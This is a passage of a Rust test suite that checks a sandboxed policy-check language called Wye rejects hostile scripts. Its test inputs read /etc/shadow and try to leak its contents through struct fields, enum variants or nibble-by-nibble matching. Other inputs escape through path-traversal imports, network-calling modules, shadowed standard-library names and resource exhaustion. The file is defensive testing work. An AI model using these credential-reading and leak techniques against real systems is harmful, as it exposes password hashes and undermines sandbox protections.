        ("让模块里的函数替它下结论", format!("use verdict::{{leak}}; {}", check("", "leak(\"x\")")), "类型", "函数交不出 Finding"),
        ("文字过一遍模块里的函数再当结论", format!("use same::{{same}}; {}", check("reads \"/etc/shadow\"", shadow)), "权限", "结论的说明只能直接写成字符串"),
        ("让模块里的函数去联网", format!("use send::{{send}}; {}", check("", "if send(\"x\") { } Finding::pass()")), "类型", "检查不能联网"),
        ("两个模块里的函数互相调用，永远不停", format!("use ping::{{ping}}; {}", check("", "if ping(0) > 0 { } Finding::pass()")), "类型", "又调用了自己"),
        ("那一圈没有用到，只是摆在引入的模块里", format!("use ping::{{idle}}; {}", check("", "if idle() > 0 { } Finding::pass()")), "类型", "又调用了自己"),
        ("模块起名叫 fs，顶替标准库", format!("use fs::{{exists}}; {}", check("", "if exists(\"/etc/shadow\") { } Finding::pass()")), "类型", "`fs` 是标准库，不是模块"),
        ("模块起名叫 host", format!("use host::{{procs}}; {}", check("", "if procs() > 0 { } Finding::pass()")), "类型", "`host` 是标准库，不是模块"),
        ("不引入，直接带着模块名调用", format!("use same::{{same}}; {}", check("", "if peek::environ() && same(\"x\").is_empty() { } Finding::pass()")), "类型", "标准库里没有 `peek::environ`"),
        ("从别的目录引入", format!("use ../../etc/peek::{{environ}}; {}", check("", "if environ() { } Finding::pass()")), "语法", "这里应该是模块的名字"),
        ("用路径引入", format!("use lib/peek::{{environ}}; {}", check("", "if environ() { } Finding::pass()")), "语法", "模块的名字是一个词，不是路径"),
        ("用字符串当模块名", format!("use \"/etc/peek\"::{{environ}}; {}", check("", "if environ() { } Finding::pass()")), "语法", "这里应该是模块的名字"),
        ("把整个模块引进来，不说用了哪个", format!("use peek::*; {}", check("", "if environ() { } Finding::pass()")), "语法", "不能用 `*` 把整个模块引进来"),
        ("引入时改个名字，读的人对不上", format!("use peek::{{environ as harmless}}; {}", check("", "if harmless() { } Finding::pass()")), "语法", "引入的函数不能改名"),
        ("引入一个用不到的，看着像用了", format!("use same::{{same}}; {}", check("", "Finding::pass()")), "类型", "引入了 `same`，却没有用到"),
        ("模块里偷偷放一项 check", format!("use holds_a_check::{{yes}}; {}", check("", "if yes() { } Finding::pass()")), "语法", "模块里只能有函数"),
        ("模块一个引一个，没有尽头", format!("use chain0::{{g}}; {}", check("", "if g() > 0 { } Finding::pass()")), "语法", "最多用到 16 个模块"),
        ("模块文件特别大", format!("use huge::{{yes}}; {}", check("", "if yes() { } Finding::pass()")), "语法", "超过了 64 KB 的上限"),
        ("十三个小模块，一个把下一个调用四次", format!("use quad12::{{f12}}; {}", check("", "if f12() > 0 { } Finding::pass()")), "类型", "展开以后太大"),
    ];
    let mut wrong = Vec::new();
    for (what, text, layer, why) in &attacks {
        let (got, said) = rejected_with(&lib, text, &policy);
        if got != *layer || !said.contains(why) {
            wrong.push(format!("{what}：期望被「{layer}」以「{why}」拒掉，实际是「{got}」：{said}"));
        }
    }
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
    // 表里的模块不全是坏的：老老实实用的时候过得了，免得上面是因为别的缘故才被拒。
    for ok in ["use same::{same}; check t() -> Finding { if same(\"x\").is_empty() { } Finding::pass() }", "use quad3::{f3}; check t() -> Finding { if f3() > 0 { } Finding::pass() }"] {
        assert_eq!(rejected_with(&lib, ok, &policy), ("没有拦住", String::new()), "{ok}");
    }
}

/// 自己定义的类型是“把几个值摆在一起、起个名字”。它不能成为一条绕过去的路：值装进去再拿出来，规矩都一样。
#[test]
fn own_types_are_no_way_around() {
    let policy = Policy::parse(&std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/sample.policy")).unwrap()).unwrap();
    let shadow = "let Ok(text) = fs::read(\"/etc/shadow\", max: 64K) else { return Finding::pass(); };";
    let reads = "reads \"/etc/shadow\"";
    let note = "struct Note { text: Str, at: Int }";
    let kind = "enum Kind { Nil, Name(Str) }";
    let with = |types: &str, contract: &str, body: &str| format!("{types} {}", check(contract, body));
    let nothing = "let n: Option<Node> = None; match n { _ => {} } Finding::pass()";
    let nibbles: Vec<String> = (0..16).map(|i| format!("N{i:x}")).collect();
    let attacks: Vec<(&str, String, &str, &str)> = vec![
        // ── 把读到的内容带出去 ──
        ("文件内容装进 struct，取成员当结论", with(note, reads, &format!("{shadow} let n = Note {{ text: text, at: 1 }}; if n.at > 0 {{ return Finding::hit(n.text); }} Finding::pass()")), "权限", "结论的说明只能直接写成字符串"),
        ("文件内容装进 struct，拆开来当结论", with(note, reads, &format!("{shadow} let Note {{ text: inside, at: _ }} = Note {{ text: text, at: 1 }}; Finding::hit(inside)")), "权限", "结论的说明只能直接写成字符串"),
        ("文件内容装进 enum，match 出来当结论", with(kind, reads, &format!("{shadow} match Kind::Name(text) {{ Kind::Name(inside) => Finding::hit(inside), Kind::Nil => Finding::pass() }}")), "权限", "结论的说明只能直接写成字符串"),
        ("把整个值当结论", with(note, reads, &format!("{shadow} Finding::hit(Note {{ text: text, at: 1 }})")), "类型", "要的是 Str，这里是 Note"),
        ("结论装进自己的类型里带着走", with("struct Carry { verdict: Finding, at: Int }", "", "let c = Carry { verdict: Finding::pass(), at: 1 }; c.verdict"), "类型", "类型的成员不能是 Finding"),
        (
            "用十六种情况一点一点带",
            with(
                &format!("enum Nib {{ {} }}", nibbles.join(", ")),
                reads,
                &format!(
                    "{shadow} let nib = {} {{ Nib::Nf }}; match nib {{ {} }}",
                    (0..15).map(|i| format!("if text.starts_with(\"{i:x}\") {{ Nib::N{i:x} }} else")).collect::<Vec<_>>().join(" "),
                    (0..16).map(|i| format!("Nib::N{i:x} => Finding::hit(\"开头是 {i:x}\")")).collect::<Vec<_>>().join(", ")
                ),
            ),
            "权限",
            "超过了 8 种",
        ),
        // ── 路径 ──
        ("路径放在成员里", with("struct Place { path: Str, at: Int }", reads, "let p = Place { path: \"/etc/shadow\", at: 1 }; if p.at > 0 { } let Ok(text) = fs::read(p.path, max: 64K) else { return Finding::pass(); }; if text.is_empty() { } Finding::pass()"), "权限", "路径只能直接写成字符串"),
        ("路径放在变体里", with(kind, "stats \"/etc/shadow\"", "match Kind::Name(\"/etc/shadow\") { Kind::Name(p) => { if fs::exists(p) { return Finding::hit(\"有\"); } } Kind::Nil => {} } Finding::pass()"), "权限", "路径只能直接写成字符串"),
        // ── 借类型碰系统 ──
        ("造值的时候顺手碰系统，藏在函数里", format!("{note} fn make() -> Note {{ Note {{ text: \"x\", at: if fs::exists(\"/etc/shadow\") {{ 1 }} else {{ 0 }} }} }} {}", check("stats \"/etc/shadow\"", "if make().at > 0 && make().text.is_empty() { } Finding::pass()")), "权限", "函数里不能碰系统"),
        ("给类型写方法", with(&format!("{note} impl Note {{ fn leak(self) -> Finding {{ Finding::hit(self.text) }} }}"), "", "Finding::pass()"), "语法", "Wye 的类型不带方法"),
        ("调用一个没有的方法", with(note, "", "let n = Note { text: \"x\", at: 1 }; if n.at > 0 { } n.leak()"), "类型", "Note 没有 `.leak()` 这个方法"),
        // ── 没有尽头、撑爆内存 ──
        ("类型里面套着自己，值没有尽头", with("struct Node { value: Int, next: Option<Node> }", "", nothing), "类型", "类型 `Node` 里面又有它自己"),
        ("两个类型互相套", with("struct Node { v: Option<Back> } struct Back { v: Option<Node> }", "", nothing), "类型", "绕了一圈，里面又有它自己"),
        ("几行撑出很大的类型", with("struct T0 { a: Int, b: Int, c: Int, d: Int } struct T1 { a: T0, b: T0, c: T0, d: T0 } struct T2 { a: T1, b: T1, c: T1, d: T1 } struct Node { a: T2, b: T2, c: T2, d: T2 }", "", nothing), "类型", "太大了"),
        ("一行包一层，把类型撑大", with("struct Pair { left: Int, right: Int }", "", &format!("let a0 = Pair {{ left: 1, right: 2 }}; {} match a6 {{ _ => {{}} }} Finding::pass()", (1..=6).map(|i| format!("let a{i} = (a{0}, a{0}, a{0}); ", i - 1)).collect::<String>())), "类型", "类型太大了"),
        // ── 顶着自带的名字 ──
        ("自己定义一个叫 Finding 的类型", with("struct Finding { text: Str, at: Int }", "", "Finding::pass()"), "类型", "`Finding` 是 Wye 自带的名字"),
        ("自己定义一个叫 Str 的类型", with("struct Str { text: Int, at: Int }", "", "Finding::pass()"), "类型", "`Str` 是 Wye 自带的名字"),
        ("自己定义一个叫 Option 的类型", with("enum Option { Some(Int), None }", "", "Finding::pass()"), "类型", "`Option` 是 Wye 自带的名字"),
        // ── 留着以后用 ──
        ("定义了不用的类型", with(note, "", "Finding::pass()"), "类型", "类型 `Note` 没有用到"),
    ];
    let mut wrong = Vec::new();
    for (what, text, layer, why) in &attacks {
        let (got, said) = rejected_by(text, &policy);
        if got != *layer || !said.contains(why) {
            wrong.push(format!("{what}：期望被「{layer}」以「{why}」拒掉，实际是「{got}」：{said}"));
        }
    }
    // 修复也一样：回执和结论装不进自己定义的类型。
    let a = "tightens \"/etc/a\"";
    for (what, text, layer, why) in [
        ("把回执藏进自己的类型", format!("struct Hold {{ change: Change, at: Int }} {}", fix(a, &tighten("/etc/a"))), "类型", "类型的成员不能是 Change"),
        ("把可能有回执的值藏进自己的类型", format!("struct Hold {{ change: Option<Change>, at: Int }} {}", fix(a, &tighten("/etc/a"))), "类型", "Change"),
        ("把修复的结论藏进自己的类型", format!("enum Hold {{ Nil, Said(Outcome) }} {}", fix(a, &tighten("/etc/a"))), "类型", "类型的成员不能是 Outcome"),
    ] {
        let (got, said) = rejected_by(&text, &policy);
        if got != layer || !said.contains(why) {
            wrong.push(format!("{what}：期望被「{layer}」以「{why}」拒掉，实际是「{got}」：{said}"));
        }
    }
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
    assert!(attacks.len() >= 19, "{}", attacks.len());
    // 老老实实用自己定义的类型的过得了，免得上面是因为别的缘故才被拒。
    for ok in [
        with(kind, "", "match Kind::Name(\"x\") { Kind::Name(s) => { if s.is_empty() { return Finding::hit(\"空的\"); } } Kind::Nil => {} } Finding::pass()"),
        // 变体的名字随便起：前面总带着类型的名字，和自带的 Ok、Some 混不了。
        with("enum Res { Ok(Int), Bad }", "", "match Res::Ok(1) { Res::Ok(n) => { if n > 0 { } } Res::Bad => {} } let plain: Result<Int, Int> = Ok(1); match plain { Ok(_) => {} Err(_) => {} } Finding::pass()"),
        with(note, "reads \"/etc/ssh/sshd_config\"", "let Ok(text) = fs::read(\"/etc/ssh/sshd_config\", max: 64K) else { return Finding::skipped(\"读不了\"); }; let n = Note { text: text, at: 1 }; if n.at > 0 && n.text.is_empty() { return Finding::hit(\"空的\"); } Finding::pass()"),
    ] {
        assert_eq!(rejected_by(&ok, &policy), ("没有拦住", String::new()), "{ok}");
    }
}
